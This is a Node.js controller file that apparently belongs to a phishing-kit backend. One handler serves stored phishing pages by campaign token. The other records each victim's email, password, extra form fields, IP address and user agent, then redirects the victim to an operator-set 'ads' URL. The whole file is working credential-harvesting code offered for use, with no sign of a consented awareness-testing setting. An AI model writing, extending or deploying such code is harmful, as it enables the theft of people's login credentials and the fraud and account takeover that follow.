const Campaign = require("../models/Campaign");
const PhishingPage = require("../models/PhishingPage");
const Victim = require("../models/Victim");
const Settings = require("../models/Settings");

// GET /p/:token — serve the phishing page
exports.serve = async (req, res) => {
  try {
    const campaign = await Campaign.getByToken(req.params.token);
    if (!campaign) return res.status(404).send("<h1>Page not found</h1>");

    const page = await PhishingPage.getById(campaign.page_id);
    if (!page) return res.status(404).send("<h1>Page not found</h1>");

    res.setHeader("Content-Type", "text/html");
    res.send(page.html_content);
  } catch (e) {
    res.status(500).send("Error");
  }
};

// POST /p/:token — capture credentials then redirect to admin's ads URL
exports.capture = async (req, res) => {
  try {
    const campaign = await Campaign.getByToken(req.params.token);
    if (!campaign) {
      const fallback = await Settings.get("redirect_url") || "https://google.com";
      return res.json({ redirect: fallback });
    }

    const ip = req.headers["x-forwarded-for"]?.split(",")[0].trim()
      || req.socket.remoteAddress
      || "unknown";
    const user_agent = req.headers["user-agent"] || "unknown";

    const { email, password, ...extra } = req.body;
    await Victim.create({
      campaign_id: campaign.id,
      user_id: campaign.user_id,
      email, password,
      extra_data: Object.keys(extra).length ? extra : null,
      ip, user_agent
    });

    // Redirect to admin-configured ads URL
    const redirect = await Settings.get("redirect_url") || "https://google.com";
    res.json({ redirect });
  } catch (e) {
    const fallback = await Settings.get("redirect_url").catch(() => "https://google.com");
    res.json({ redirect: fallback });
  }
};
